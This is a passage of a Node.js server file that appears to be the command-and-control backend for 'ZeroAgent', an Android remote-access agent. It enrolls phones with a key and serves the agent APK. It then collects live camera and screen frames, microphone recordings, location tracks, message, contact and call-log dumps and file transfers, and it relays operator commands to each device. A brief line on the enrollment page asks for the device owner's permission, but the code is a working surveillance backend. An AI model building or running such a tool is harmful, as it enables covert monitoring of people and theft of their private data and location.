'use strict';

const http = require('http');
const fs = require('fs');
const os = require('os');
const path = require('path');
const crypto = require('crypto');
const { WebSocketServer } = require('ws');

const config = require('./config');
const { Store, safeId } = require('./store');
const { WavFile } = require('./audio');
const { Users, Sessions, LoginLimiter, verifyPassword } = require('./users');

const users = new Users(config.DATA, config.adminToken);
const sessions = new Sessions(config.DATA);
const limiter = new LoginLimiter();
const store = new Store(config.DATA);

const devices = new Map();
const dashboards = new Set();
const locations = new Map();

const SESSION_COOKIE = 'zero_session';

const MIME = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'application/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon',
  '.wav': 'audio/wav',
  '.apk': 'application/vnd.android.package-archive',
};

/* ------------------------------- helpers ------------------------------- */

function json(res, code, payload) {
  const body = Buffer.from(JSON.stringify(payload));
  res.writeHead(code, {
    'Content-Type': 'application/json; charset=utf-8',
    'Content-Length': body.length,
    'Cache-Control': 'no-store',
    'X-Content-Type-Options': 'nosniff',
    'Referrer-Policy': 'no-referrer',
  });
  res.end(body);
}

function safeEqual(a, b) {
  if (!a || !b) {
    return false;
  }
  const left = Buffer.from(String(a));
  const right = Buffer.from(String(b));
  if (left.length !== right.length) {
    return false;
  }
  return crypto.timingSafeEqual(left, right);
}

function parseCookies(header) {
  const out = {};
  String(header || '').split(';').forEach((part) => {
    const idx = part.indexOf('=');
    if (idx > 0) {
      out[part.slice(0, idx).trim()] = decodeURIComponent(part.slice(idx + 1).trim());
    }
  });
  return out;
}

function clientIp(req) {
  if (config.trustProxy) {
    const forwarded = req.headers['x-forwarded-for'];
    if (forwarded) {
      return String(forwarded).split(',')[0].trim();
    }
  }
  return (req.socket && req.socket.remoteAddress) || 'unknown';
}

function isHttps(req) {
  if (req.socket && req.socket.encrypted) {
    return true;
  }
  if (config.trustProxy) {
    const proto = String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim();
    if (proto === 'https') {
      return true;
    }
  }
  return config.publicBaseUrl.startsWith('https://');
}

function setSessionCookie(res, req, token, maxAgeSeconds) {
  const bits = [
    `${SESSION_COOKIE}=${encodeURIComponent(token)}`,
    'HttpOnly',
    'SameSite=Strict',
    'Path=/',
    `Max-Age=${maxAgeSeconds}`,
  ];
  if (isHttps(req)) {
    bits.push('Secure');
  }
  res.setHeader('Set-Cookie', bits.join('; '));
}

/** Resolves the operator session for a REST request. */
function sessionUser(req) {
  const token = parseCookies(req.headers.cookie)[SESSION_COOKIE];
  const record = sessions.resolve(token);
  if (!record) {
    return null;
  }
  const user = users.findById(record.userId);
  if (!user || user.disabled) {
    return null;
  }
  return { user, record, token };
}

function readJson(req, limit = 2 * 1024 * 1024) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on('data', (chunk) => {
      size += chunk.length;
      if (size > limit) {
        reject(new Error('body too large'));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });
    req.on('end', () => {
      try {
        resolve(chunks.length ? JSON.parse(Buffer.concat(chunks).toString('utf8')) : {});
      } catch (err) {
        reject(new Error('invalid json'));
      }
    });
    req.on('error', reject);
  });
}

function publicBase(req) {
  if (config.publicBaseUrl) {
    return config.publicBaseUrl;
  }
  const proto = config.trustProxy
    ? String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim()
    : '';
  const host = config.trustProxy
    ? String(req.headers['x-forwarded-host'] || req.headers.host || '')
    : String(req.headers.host || '');
  const scheme = proto || (req.socket && req.socket.encrypted ? 'https' : 'http');
  return `${scheme}://${host || `localhost:${config.PORT}`}`;
}

function sendFile(res, filePath, extraHeaders) {
  let stat;
  try {
    stat = fs.statSync(filePath);
  } catch (err) {
    json(res, 404, { error: 'not found' });
    return;
  }
  if (!stat.isFile()) {
    json(res, 404, { error: 'not found' });
    return;
  }
  const headers = {
    'Content-Type': MIME[path.extname(filePath).toLowerCase()] || 'application/octet-stream',
    'Content-Length': stat.size,
    'Cache-Control': 'no-store',
    'X-Content-Type-Options': 'nosniff',
    ...(extraHeaders || {}),
  };
  res.writeHead(200, headers);
  fs.createReadStream(filePath).pipe(res);
}

function servePublic(res, urlPath) {
  const clean = urlPath.replace(/^\/+/, '').replace(/\.\./g, '');
  const target = path.join(config.publicDir, clean);
  if (!target.startsWith(config.publicDir)) {
    json(res, 403, { error: 'forbidden' });
    return;
  }
  sendFile(res, target);
}

// React console lives in public/dashboard (built by `npm --prefix dashboard run build`).
// Unknown sub-paths fall back to index.html so client-side routing keeps working.
const dashboardDir = path.join(config.publicDir, 'dashboard');
function serveDashboard(res, urlPath) {
  const rel = urlPath.replace(/^\/dashboard\/?/, '');
  const clean = rel.replace(/\.\./g, '').replace(/^\/+/, '');
  const target = path.join(dashboardDir, clean || 'index.html');
  if (!target.startsWith(dashboardDir)) {
    json(res, 403, { error: 'forbidden' });
    return;
  }
  try {
    if (clean && fs.statSync(target).isFile()) {
      return sendFile(res, target);
    }
  } catch (err) {
    /* fall through to the SPA entry */
  }
  return sendFile(res, path.join(dashboardDir, 'index.html'));
}

/* --------------------------- device registry --------------------------- */

function session(id) {
  let entry = devices.get(id);
  if (!entry) {
    entry = {
      id,
      ws: null,
      info: {},
      state: {},
      online: false,
      ownerId: null,
      audio: null,
      lastFrameWrite: 0,
    };
    devices.set(id, entry);
  }
  return entry;
}

function ownerIdOf(id) {
  const entry = devices.get(id);
  if (entry && entry.ownerId) {
    return entry.ownerId;
  }
  const meta = store.loadMeta(id);
  return meta ? meta.ownerId || null : null;
}

function canAccess(user, deviceId) {
  if (!user) {
    return false;
  }
  if (user.role === 'admin') {
    return true;
  }
  return ownerIdOf(deviceId) === user.id;
}

function ownerName(ownerId) {
  if (!ownerId) {
    return null;
  }
  const user = users.findById(ownerId);
  return user ? user.username : null;
}

function summary(entry) {
  const meta = store.loadMeta(entry.id) || {};
  const info = entry.info || {};
  return {
    id: entry.id,
    online: entry.online,
    info,
    state: entry.state || {},
    meta: { ...meta, name: meta.alias || info.name || meta.name },
    ownerId: meta.ownerId || entry.ownerId || null,
    owner: ownerName(meta.ownerId || entry.ownerId || null),
    audio: entry.audio ? { name: entry.audio.name, startedAt: entry.audio.startedAt } : null,
  };
}

function deviceList(user) {
  const ids = new Set(devices.keys());
  for (const meta of store.listDevices()) {
    ids.add(meta.id);
  }
  const list = Array.from(ids)
    .map((id) => summary(session(id)))
    .filter((item) => user.role === 'admin' || item.ownerId === user.id);
  list.sort((a, b) => {
    const ao = typeof a.meta.order === 'number' ? a.meta.order : 1e9;
    const bo = typeof b.meta.order === 'number' ? b.meta.order : 1e9;
    if (ao !== bo) {
      return ao - bo;
    }
    const at = a.meta.lastSeen || 0;
    const bt = b.meta.lastSeen || 0;
    return bt - at;
  });
  return list;
}

function broadcastDevices() {
  for (const client of dashboards) {
    if (client.ws.readyState !== 1) {
      continue;
    }
    try {
      client.ws.send(JSON.stringify({ t: 'devices', devices: deviceList(client.user) }));
    } catch (err) {
      /* ignore */
    }
  }
}

function toDevice(id, message) {
  const entry = devices.get(id);
  if (!entry || !entry.ws || entry.ws.readyState !== 1) {
    return false;
  }
  entry.ws.send(JSON.stringify(message));
  return true;
}

function toDashboards(id, message) {
  const text = JSON.stringify({ ...message, deviceId: id });
  for (const client of dashboards) {
    if (client.deviceId === id && client.ws.readyState === 1) {
      if (!canAccess(client.user, id)) {
        continue;
      }
      client.ws.send(text);
    }
  }
}

function toDashboardBinary(id, frame) {
  for (const client of dashboards) {
    if (client.deviceId === id && client.ws.readyState === 1) {
      if (!canAccess(client.user, id)) {
        continue;
      }
      client.ws.send(frame);
    }
  }
}

function ensureAudio(entry) {
  if (entry.audio) {
    return entry.audio.wav;
  }
  const name = `audio-${new Date().toISOString().replace(/[:.]/g, '-')}.wav`;
  const filePath = path.join(store.audioDir(entry.id), name);
  const wav = new WavFile(filePath, 16000, 1, 16);
  entry.audio = { wav, name, startedAt: Date.now(), filePath };
  toDashboards(entry.id, {
    t: 'audio',
    op: 'started',
    name,
    url: `/api/devices/${encodeURIComponent(entry.id)}/audio/${encodeURIComponent(name)}`,
  });
  return wav;
}

function closeAudio(entry) {
  if (!entry.audio) {
    return;
  }
  const info = entry.audio.wav.close();
  const name = entry.audio.name;
  entry.audio = null;
  toDashboards(entry.id, {
    t: 'audio',
    op: 'stopped',
    name,
    bytes: info.bytes,
    url: `/api/devices/${encodeURIComponent(entry.id)}/audio/${encodeURIComponent(name)}`,
  });
}

function storeFrameThrottled(entry, jpeg) {
  const now = Date.now();
  if (now - entry.lastFrameWrite < 1500) {
    return;
  }
  entry.lastFrameWrite = now;
  try {
    fs.writeFile(path.join(store.frameDir(entry.id), 'last.jpg'), jpeg, () => {});
  } catch (err) {
    /* ignore */
  }
}

/* ------------------------- device → server ----------------------------- */

function handleDeviceJson(entry, msg) {
  switch (msg.t) {
    case 'hello': {
      entry.info = { ...msg, connectedAt: Date.now() };
      const existing = store.loadMeta(entry.id) || {};
      const meta = store.saveMeta(entry.id, {
        ownerId: entry.ownerId,
        name: msg.name || msg.model || entry.id,
        model: msg.model,
        manufacturer: msg.manufacturer,
        android: msg.android,
        release: msg.release,
        root: Boolean(msg.root),
        battery: msg.battery,
        perms: msg.perms,
      });
      toDashboards(entry.id, { t: 'hello', info: entry.info, meta });
      broadcastDevices();
      if (!existing.ownerId) {
        store.saveMeta(entry.id, { ownerId: entry.ownerId });
      }
      break;
    }
    case 'state': {
      entry.state = msg;
      store.saveMeta(entry.id, {
        state: { screen: msg.screen, camera: msg.camera, audio: msg.audio, location: msg.location },
      });
      if (!msg.audio) {
        closeAudio(entry);
      }
      toDashboards(entry.id, { t: 'state', state: msg });
      broadcastDevices();
      break;
    }
    case 'location': {
      const list = locations.get(entry.id) || [];
      list.push({ lat: msg.lat, lon: msg.lon, acc: msg.acc, ts: msg.ts, provider: msg.provider });
      while (list.length > 500) {
        list.shift();
      }
      locations.set(entry.id, list);
      toDashboards(entry.id, { t: 'location', point: list[list.length - 1] });
      break;
    }
    case 'dump': {
      const result = store.appendDump(entry.id, msg.kind, msg.part || 0, msg.items || [], Boolean(msg.last));
      toDashboards(entry.id, {
        t: 'dump',
        kind: msg.kind,
        part: msg.part || 0,
        last: Boolean(msg.last),
        count: result.count,
        total: result.total || result.count,
      });
      if (msg.last) {
        store.saveMeta(entry.id, { lastDump: { kind: msg.kind, count: result.count, at: Date.now() } });
      }
      break;
    }
    case 'xfer': {
      handleXfer(entry, msg);
      break;
    }
    default: {
      toDashboards(entry.id, msg);
    }
  }
}

function handleXfer(entry, msg) {
  if (msg.op === 'begin') {
    const record = store.beginTransfer(entry.id, msg.id, msg);
    toDashboards(entry.id, {
      t: 'xfer',
      op: 'begin',
      id: msg.id,
      name: record.name,
      kind: record.kind,
      size: msg.size,
      devicePath: msg.path,
    });
    return;
  }
  if (msg.op === 'end') {
    store.endTransfer(entry.id, msg.id).then((info) => {
      if (info) {
        toDashboards(entry.id, { t: 'xfer', op: 'stored', ...info });
      }
    });
    return;
  }
  if (msg.op === 'error') {
    store.abortTransfer(entry.id, msg.id);
    toDashboards(entry.id, { t: 'xfer', op: 'error', id: msg.id, message: msg.message });
  }
}

function handleDeviceBinary(entry, buffer) {
  if (!buffer || buffer.length < 2) {
    return;
  }
  const channel = buffer[0];
  if (channel === 1) {
    storeFrameThrottled(entry, buffer.slice(2));
    toDashboardBinary(entry.id, buffer);
    return;
  }
  if (channel === 2) {
    toDashboardBinary(entry.id, buffer);
    return;
  }
  if (channel === 3) {
    const pcm = buffer.slice(2);
    ensureAudio(entry).write(pcm);
    toDashboardBinary(entry.id, buffer);
    return;
  }
  if (channel === 4) {
    if (buffer.length <= 5) {
      return;
    }
    const xferId = buffer.readUInt32BE(1);
    store.transferChunk(entry.id, xferId, buffer.slice(5));
  }
}

function handleDeviceSocket(ws, req, url) {
  const key = url.searchParams.get('key');
  const user = users.byDeviceKey(key);
  if (!user) {
    ws.close(4003, 'invalid device key');
    return;
  }
  if (user.disabled) {
    ws.close(4003, 'user disabled');
    return;
  }
  const id = safeId(url.searchParams.get('id'));
  if (!id || id === 'unknown') {
    ws.close(4004, 'device id required');
    return;
  }

  const meta = store.loadMeta(id);
  const existingOwner = meta && meta.ownerId;
  if (existingOwner && existingOwner !== user.id && user.role !== 'admin') {
    ws.close(4007, 'device belongs to another user');
    return;
  }

  const entry = session(id);
  if (entry.ws && entry.ws.readyState === 1) {
    try {
      entry.ws.close(4005, 'replaced');
    } catch (err) {
      /* ignore */
    }
  }
  entry.ws = ws;
  entry.online = true;
  entry.ownerId = existingOwner || user.id;
  store.saveMeta(id, {
    ownerId: entry.ownerId,
    lastIp: clientIp(req),
    lastRemote: ws._socket ? ws._socket.remoteAddress : '',
  });
  broadcastDevices();

  let helloSeen = false;
  const helloTimer = setTimeout(() => {
    if (!helloSeen) {
      ws.close(4006, 'hello timeout');
    }
  }, 15000);

  ws.on('message', (data, isBinary) => {
    try {
      if (isBinary) {
        handleDeviceBinary(entry, Buffer.isBuffer(data) ? data : Buffer.from(data));
        return;
      }
      const msg = JSON.parse(data.toString());
      if (msg.t === 'hello') {
        helloSeen = true;
        clearTimeout(helloTimer);
      }
      handleDeviceJson(entry, msg);
    } catch (err) {
      /* ignore malformed frame */
    }
  });

  ws.on('close', () => {
    clearTimeout(helloTimer);
    if (entry.ws === ws) {
      entry.ws = null;
      entry.online = false;
      entry.info = { ...entry.info, connected: false };
      closeAudio(entry);
      broadcastDevices();
    }
  });

  ws.on('error', () => {});

  ws.send(JSON.stringify({ t: 'welcome', serverTime: Date.now() }));
}

/* ------------------------ dashboard → server --------------------------- */

function snapshot(entry) {
  return {
    t: 'info',
    device: summary(entry),
    locations: (locations.get(entry.id) || []).slice(-100),
  };
}

function originAllowed(req) {
  const origin = req.headers.origin;
  if (!origin) {
    return true;
  }
  try {
    const parsed = new URL(origin);
    const host = String(req.headers['x-forwarded-host'] || req.headers.host || '').split(',')[0].trim();
    return Boolean(host) && parsed.host.toLowerCase() === host.toLowerCase();
  } catch (err) {
    return false;
  }
}

function handleDashboardSocket(ws, req, url) {
  if (!originAllowed(req)) {
    ws.close(4001, 'bad origin');
    return;
  }
  const token = parseCookies(req.headers.cookie)[SESSION_COOKIE];
  const record = sessions.resolve(token);
  const user = record ? users.findById(record.userId) : null;
  if (!user || user.disabled) {
    ws.close(4001, 'unauthorized');
    return;
  }

  const client = { ws, deviceId: null, user };
  dashboards.add(client);
  ws.send(JSON.stringify({ t: 'devices', devices: deviceList(user) }));
  ws.send(JSON.stringify({ t: 'me', user: users.publicView(user) }));

  ws.on('message', (data, isBinary) => {
    if (isBinary) {
      return;
    }
    let msg;
    try {
      msg = JSON.parse(data.toString());
    } catch (err) {
      return;
    }
    if (process.env.DEBUG_WS) {
      console.log(`[ws] ${user.username} ${msg.t}${msg.deviceId ? ` ${msg.deviceId}` : ''}`);
    }
    if (msg.t === 'select') {
      const id = safeId(msg.deviceId);
      if (!canAccess(user, id)) {
        ws.send(JSON.stringify({ t: 'log', source: 'server', message: 'not authorized for this device', deviceId: id }));
        return;
      }
      client.deviceId = id;
      const entry = session(id);
      ws.send(JSON.stringify(snapshot(entry)));
      try {
        const frame = fs.readFileSync(path.join(store.frameDir(id), 'last.jpg'));
        ws.send(Buffer.concat([Buffer.from([1, 0]), frame]));
      } catch (err) {
        /* no frame yet */
      }
      return;
    }
    if (msg.t === 'cmd') {
      const id = safeId(msg.deviceId || client.deviceId);
      if (!id) {
        return;
      }
      if (!canAccess(user, id)) {
        ws.send(JSON.stringify({ t: 'log', source: 'server', message: 'not authorized for this device', deviceId: id }));
        return;
      }
      if (msg.cmd && msg.cmd.t === 'audio' && msg.cmd.on === false) {
        closeAudio(session(id));
      }
      const ok = toDevice(id, msg.cmd);
      if (!ok) {
        ws.send(JSON.stringify({ t: 'log', source: 'server', message: 'device offline', deviceId: id }));
      }
      return;
    }
    if (msg.t === 'refresh') {
      ws.send(JSON.stringify({ t: 'devices', devices: deviceList(user) }));
    }
  });

  ws.on('close', () => dashboards.delete(client));
  ws.on('error', () => {});
}

/* ------------------------------- pages --------------------------------- */

function landingHtml(req, user) {
  const base = publicBase(req);
  const deep = `zeroagent://enroll?server=${encodeURIComponent(base)}&key=${encodeURIComponent(user.deviceKey)}`;
  return `<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>ZeroAgent — Authorized Test Enrollment</title>
<style>
body{font-family:system-ui,-apple-system,Segoe UI,Roboto,sans-serif;background:#0b1220;color:#e5e7eb;margin:0;padding:24px;line-height:1.55}
.card{max-width:660px;margin:0 auto;background:#111827;border:1px solid #1f2937;border-radius:16px;padding:26px}
h1{font-size:22px;margin:0 0 6px}
p{color:#9ca3af}
.step{border-left:3px solid #22d3ee;padding-left:14px;margin:18px 0}
a.btn{display:inline-block;background:#22d3ee;color:#06202a;font-weight:700;padding:12px 18px;border-radius:10px;text-decoration:none;margin-top:8px}
code{background:#0b1220;border:1px solid #1f2937;border-radius:6px;padding:2px 6px;word-break:break-all;font-size:12px;display:block;margin-top:6px}
.small{font-size:12px;color:#6b7280}
.btn2{background:#1f2937;color:#e5e7eb;border:1px solid #334155;font-weight:600;padding:10px 14px;border-radius:10px;margin-top:8px;cursor:pointer;font-size:13px}
</style></head><body><div class="card">
<h1>ZeroAgent — Authorized Test Enrollment</h1>
<p>Enrollment for operator <strong>${escapeHtml(user.displayName)}</strong> (${escapeHtml(user.username)}). Only install the agent on a device you own or have written permission to test.</p>
<div class="step"><strong>1. Install the agent APK</strong><br>
<a class="btn" href="/download/apk?key=${encodeURIComponent(user.deviceKey)}">Download APK</a></div>
<div class="step"><strong>2. Open the enrollment link on the device</strong>
<p class="small">Install the APK first, then tap the button below. Android asks whether to open ZeroAgent.</p>
<a class="btn" href="${escapeHtml(deep)}">Open ZeroAgent with this server</a>
<code id="deep">${escapeHtml(deep)}</code>
<button class="btn2" onclick="navigator.clipboard.writeText(document.getElementById('deep').textContent).then(()=>{this.textContent='copied'}).catch(()=>{})">Copy link</button>
<p class="small">If the button does not open the app, open ZeroAgent and enter these values manually:</p>
<code>server: ${escapeHtml(base)}</code>
<code>key:    ${escapeHtml(user.deviceKey)}</code>
</div>
<div class="step"><strong>3. Grant the required on-device permissions</strong>
<p class="small">Android shows runtime prompts for camera, microphone, location, SMS, contacts, call logs and screen capture. Nothing is collected before those prompts are approved.</p></div>
<div class="step"><strong>4. Start the agent</strong>
<p class="small">Open the app, tap “Grant runtime permissions”, “Enable screen capture”, then “Start agent”. The device appears on this operator's dashboard only.</p></div>
<p class="small">USB alternative: <code>adb install -r app-debug.apk &amp;&amp; adb shell am start -a android.intent.action.VIEW -d "${escapeHtml(deep)}" com.zeroagent.lab</code></p>
</div></body></html>`;
}

function escapeHtml(value) {
  return String(value == null ? '' : value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

function loginHtml() {
  return fs.readFileSync(path.join(config.publicDir, 'login.html'));
}

/* ------------------------------- routes -------------------------------- */

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const pathname = url.pathname;
  const ctx = sessionUser(req);

  try {
    if (pathname === '/health') {
      return json(res, 200, {
        ok: true,
        devices: devices.size,
        online: Array.from(devices.values()).filter((d) => d.online).length,
        users: users.all().length,
        publicBase: config.publicBaseUrl || null,
      });
    }

    if (pathname === '/api/login' && req.method === 'POST') {
      const ip = clientIp(req);
      if (!limiter.check(ip)) {
        return json(res, 429, { error: 'too many attempts, try again later' });
      }
      const body = await readJson(req);
      const username = String(body.username || (body.token ? 'admin' : '')).trim();
      const password = String(body.password || body.token || '');
      let user = users.findByUsername(username);
      let ok = Boolean(user && !user.disabled && verifyPassword(password, user.passHash));
      if (!ok && username === 'admin' && safeEqual(password, config.adminToken)) {
        user = users.findByUsername('admin');
        ok = Boolean(user && !user.disabled);
      }
      if (!ok) {
        limiter.fail(ip);
        return json(res, 401, { error: 'invalid username or password' });
      }
      limiter.reset(ip);
      const created = sessions.create(user.id, { ip, ua: req.headers['user-agent'] });
      setSessionCookie(res, req, created.token, Math.floor(config.sessionTtlMs / 1000));
      users.touchLogin(user.id);
      return json(res, 200, {
        ok: true,
        user: users.publicView(user),
        expires: created.expires,
      });
    }

    if (pathname === '/api/logout' || (pathname === '/api/logout' && req.method === 'POST')) {
      if (ctx) {
        sessions.destroy(ctx.token);
      }
      setSessionCookie(res, req, '', 0);
      return json(res, 200, { ok: true });
    }

    if (pathname === '/login') {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
      return res.end(loginHtml());
    }

    if (pathname === '/dashboard' || pathname.startsWith('/dashboard/')) {
      return serveDashboard(res, pathname);
    }

    if (pathname === '/legacy') {
      return sendFile(res, path.join(config.publicDir, 'index.html'));
    }

    if (pathname === '/') {
      if (!ctx) {
        res.writeHead(302, { Location: '/login' });
        return res.end();
      }
      const reactIndex = path.join(dashboardDir, 'index.html');
      if (fs.existsSync(reactIndex)) {
        return sendFile(res, reactIndex);
      }
      return sendFile(res, path.join(config.publicDir, 'index.html'));
    }

    if (pathname.startsWith('/d/')) {
      const key = decodeURIComponent(pathname.slice(3));
      const user = users.byDeviceKey(key);
      if (!user || user.disabled) {
        return json(res, 404, { error: 'invalid enrollment key' });
      }
      const body = Buffer.from(landingHtml(req, user));
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': body.length });
      return res.end(body);
    }

    if (pathname === '/download/apk') {
      const user = users.byDeviceKey(url.searchParams.get('key'));
      if (!user) {
        return json(res, 403, { error: 'invalid key' });
      }
      return sendFile(res, config.apkPath, {
        'Content-Disposition': 'attachment; filename="zeroagent.apk"',
      });
    }

    /* ---------------------------- user APIs ---------------------------- */

    if (pathname === '/api/me' && req.method === 'GET') {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      const base = publicBase(req);
      return json(res, 200, {
        user: users.publicView(ctx.user),
        publicBase: base,
        enrollment: {
          key: ctx.user.deviceKey,
          path: `/d/${ctx.user.deviceKey}`,
          url: `${base}/d/${ctx.user.deviceKey}`,
          apk: `${base}/download/apk?key=${ctx.user.deviceKey}`,
        },
        devices: deviceList(ctx.user),
      });
    }

    if (pathname === '/api/me/password' && req.method === 'POST') {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      const body = await readJson(req);
      if (!verifyPassword(String(body.current || ''), ctx.user.passHash)) {
        return json(res, 403, { error: 'current password is wrong' });
      }
      users.setPassword(ctx.user.id, body.password);
      sessions.destroyForUser(ctx.user.id);
      const created = sessions.create(ctx.user.id, { ip: clientIp(req), ua: req.headers['user-agent'] });
      setSessionCookie(res, req, created.token, Math.floor(config.sessionTtlMs / 1000));
      return json(res, 200, { ok: true });
    }

    if (pathname === '/api/me/rotate-key' && req.method === 'POST') {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      const key = users.rotateDeviceKey(ctx.user.id);
      return json(res, 200, { ok: true, deviceKey: key, enrollment: `${publicBase(req)}/d/${key}` });
    }

    if (pathname === '/api/devices' && req.method === 'GET') {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      return json(res, 200, { devices: deviceList(ctx.user) });
    }

    if (pathname === '/api/devices/order' && req.method === 'POST') {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      const body = await readJson(req);
      const ids = Array.isArray(body.ids) ? body.ids.map((id) => safeId(id)).filter(Boolean) : [];
      const unique = Array.from(new Set(ids));
      for (const id of unique) {
        if (!canAccess(ctx.user, id)) {
          return json(res, 403, { error: `not allowed to order ${id}` });
        }
      }
      unique.forEach((id, index) => store.saveMeta(id, { order: index }));
      broadcastDevices();
      return json(res, 200, { ok: true, order: unique });
    }

    const devicePatchMatch = pathname.match(/^\/api\/devices\/([^/]+)$/);
    if (devicePatchMatch && req.method === 'PATCH') {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      const id = safeId(decodeURIComponent(devicePatchMatch[1]));
      if (!canAccess(ctx.user, id)) {
        return json(res, 403, { error: 'forbidden' });
      }
      const body = await readJson(req);
      if (body.alias !== undefined) {
        store.saveMeta(id, { alias: String(body.alias).slice(0, 60) });
      }
      broadcastDevices();
      return json(res, 200, { ok: true, device: summary(session(id)) });
    }

    /* --------------------------- admin APIs ---------------------------- */

    if (pathname.startsWith('/api/admin/')) {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      if (ctx.user.role !== 'admin') {
        return json(res, 403, { error: 'admin only' });
      }

      if (pathname === '/api/admin/users' && req.method === 'GET') {
        const list = users.all().map((user) => ({
          ...users.publicView(user),
          deviceCount: store.listDevices().filter((meta) => meta.ownerId === user.id).length,
          onlineCount: Array.from(devices.values()).filter((d) => d.online && d.ownerId === user.id).length,
        }));
        return json(res, 200, { users: list });
      }

      if (pathname === '/api/admin/users' && req.method === 'POST') {
        const body = await readJson(req);
        try {
          const user = users.create(body);
          return json(res, 200, { ok: true, user: users.publicView(user) });
        } catch (err) {
          return json(res, 400, { error: String(err.message || err) });
        }
      }

      const adminUserMatch = pathname.match(/^\/api\/admin\/users\/([^/]+)(?:\/(password|rotate-key))?$/);
      if (adminUserMatch) {
        const targetId = safeId(decodeURIComponent(adminUserMatch[1]));
        const action = adminUserMatch[2];
        if (req.method === 'PATCH' && !action) {
          const body = await readJson(req);
          try {
            const user = users.update(targetId, body);
            if (body.disabled) {
              sessions.destroyForUser(targetId);
              for (const entry of devices.values()) {
                if (entry.ownerId === targetId && entry.ws) {
                  try {
                    entry.ws.close(4003, 'user disabled');
                  } catch (err) {
                    /* ignore */
                  }
                }
              }
            }
            broadcastDevices();
            return json(res, 200, { ok: true, user: users.publicView(user) });
          } catch (err) {
            return json(res, 400, { error: String(err.message || err) });
          }
        }
        if (req.method === 'POST' && action === 'password') {
          const body = await readJson(req);
          try {
            users.setPassword(targetId, body.password);
            sessions.destroyForUser(targetId);
            return json(res, 200, { ok: true });
          } catch (err) {
            return json(res, 400, { error: String(err.message || err) });
          }
        }
        if (req.method === 'POST' && action === 'rotate-key') {
          try {
            const key = users.rotateDeviceKey(targetId);
            return json(res, 200, { ok: true, deviceKey: key });
          } catch (err) {
            return json(res, 400, { error: String(err.message || err) });
          }
        }
        if (req.method === 'DELETE' && !action) {
          const owned = store.listDevices().filter((meta) => meta.ownerId === targetId);
          if (owned.length > 0) {
            return json(res, 409, {
              error: `user owns ${owned.length} device(s); reassign them first`,
              deviceIds: owned.map((meta) => meta.id),
            });
          }
          try {
            users.remove(targetId);
            sessions.destroyForUser(targetId);
            return json(res, 200, { ok: true });
          } catch (err) {
            return json(res, 400, { error: String(err.message || err) });
          }
        }
      }

      if (pathname === '/api/admin/devices' && req.method === 'GET') {
        return json(res, 200, { devices: deviceList(ctx.user) });
      }

      const deviceDeleteMatch = pathname.match(/^\/api\/admin\/devices\/([^/]+)$/);
      if (deviceDeleteMatch && req.method === 'DELETE') {
        const id = safeId(decodeURIComponent(deviceDeleteMatch[1]));
        const entry = devices.get(id);
        if (entry) {
          closeAudio(entry);
          try {
            if (entry.ws) entry.ws.close(4008, 'device removed');
          } catch (err) {
            /* ignore */
          }
          devices.delete(id);
        }
        locations.delete(id);
        store.removeDevice(id);
        broadcastDevices();
        return json(res, 200, { ok: true });
      }

      const ownerMatch = pathname.match(/^\/api\/admin\/devices\/([^/]+)\/owner$/);
      if (ownerMatch && req.method === 'POST') {
        const id = safeId(decodeURIComponent(ownerMatch[1]));
        const body = await readJson(req);
        const userId = body.userId ? safeId(body.userId) : null;
        if (userId && !users.findById(userId)) {
          return json(res, 400, { error: 'target user not found' });
        }
        store.saveMeta(id, { ownerId: userId });
        const entry = session(id);
        entry.ownerId = userId;
        broadcastDevices();
        return json(res, 200, { ok: true, device: summary(entry) });
      }
    }

    /* ------------------------ device resources ------------------------- */

    const apiMatch = pathname.match(/^\/api\/devices\/([^/]+)\/(dumps|files|audio|location|frame)(?:\/([^/]+))?$/);
    if (apiMatch) {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      const id = safeId(decodeURIComponent(apiMatch[1]));
      if (!canAccess(ctx.user, id)) {
        return json(res, 403, { error: 'forbidden' });
      }
      const kind = apiMatch[2];
      const extra = apiMatch[3] ? decodeURIComponent(apiMatch[3]) : null;
      if (kind === 'dumps') {
        return json(res, 200, store.readDump(id, safeId(extra || '')));
      }
      if (kind === 'files') {
        return json(res, 200, { files: store.listStored(id, url.searchParams.get('bucket') || 'files') });
      }
      if (kind === 'audio') {
        if (extra) {
          const target = path.join(store.audioDir(id), path.basename(extra));
          if (!fs.existsSync(target)) {
            return json(res, 404, { error: 'not found' });
          }
          res.writeHead(200, { 'Content-Type': 'audio/wav', 'Content-Length': fs.statSync(target).size });
          return fs.createReadStream(target).pipe(res);
        }
        let names = [];
        try {
          names = fs.readdirSync(store.audioDir(id)).filter((n) => n.endsWith('.wav'));
        } catch (err) {
          names = [];
        }
        return json(res, 200, {
          clips: names.map((name) => ({
            name,
            url: `/api/devices/${encodeURIComponent(id)}/audio/${encodeURIComponent(name)}`,
            size: fs.statSync(path.join(store.audioDir(id), name)).size,
          })),
        });
      }
      if (kind === 'location') {
        return json(res, 200, { points: locations.get(id) || [] });
      }
      if (kind === 'frame') {
        return sendFile(res, path.join(store.frameDir(id), 'last.jpg'));
      }
    }

    const fileMatch = pathname.match(/^\/api\/devices\/([^/]+)\/file\/([^/]+)$/);
